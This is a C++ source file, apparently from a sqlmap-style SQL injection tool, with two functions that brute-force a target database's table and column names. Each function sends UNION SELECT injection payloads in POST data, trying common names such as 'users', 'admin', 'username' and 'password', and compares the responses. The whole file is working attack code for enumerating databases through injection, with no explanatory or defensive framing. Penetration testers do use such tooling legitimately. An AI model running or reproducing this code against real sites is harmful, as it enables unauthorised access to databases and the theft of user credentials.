#include "BruteForce.h"
#include "HttpRequest.h"
#include "Detection.h"

std::vector<std::string> BruteForce::BruteCommonTable(const SqlmapConfig& cfg, const std::string& dbName, DBType dbType)
{
    std::vector<std::string> tableDict = { "users","admin","member","account","login","user","data","log" };
    std::vector<std::string> result;
    std::string originResp = HttpRequest::SendRequest(cfg);
    for (auto& tbl : tableDict)
    {
        SqlmapConfig tempCfg = cfg;
        tempCfg.postData = "' UNION SELECT 1 FROM " + dbName + "." + tbl + "-- -";
        std::string resp = HttpRequest::SendRequest(tempCfg);
        if (Detection::CheckInjectVuln(originResp, resp, cfg))
            result.push_back(tbl);
    }
    return result;
}

std::vector<std::string> BruteForce::BruteCommonColumn(const SqlmapConfig& cfg, const std::string& tableName, DBType dbType)
{
    std::vector<std::string> colDict = { "id","username","password","pwd","user","mail","phone","status" };
    std::vector<std::string> result;
    std::string originResp = HttpRequest::SendRequest(cfg);
    for (auto& col : colDict)
    {
        SqlmapConfig tempCfg = cfg;
        tempCfg.postData = "' UNION SELECT " + col + " FROM " + tableName + "-- -";
        std::string resp = HttpRequest::SendRequest(tempCfg);
        if (Detection::CheckInjectVuln(originResp, resp, cfg))
            result.push_back(col);
    }
    return result;
}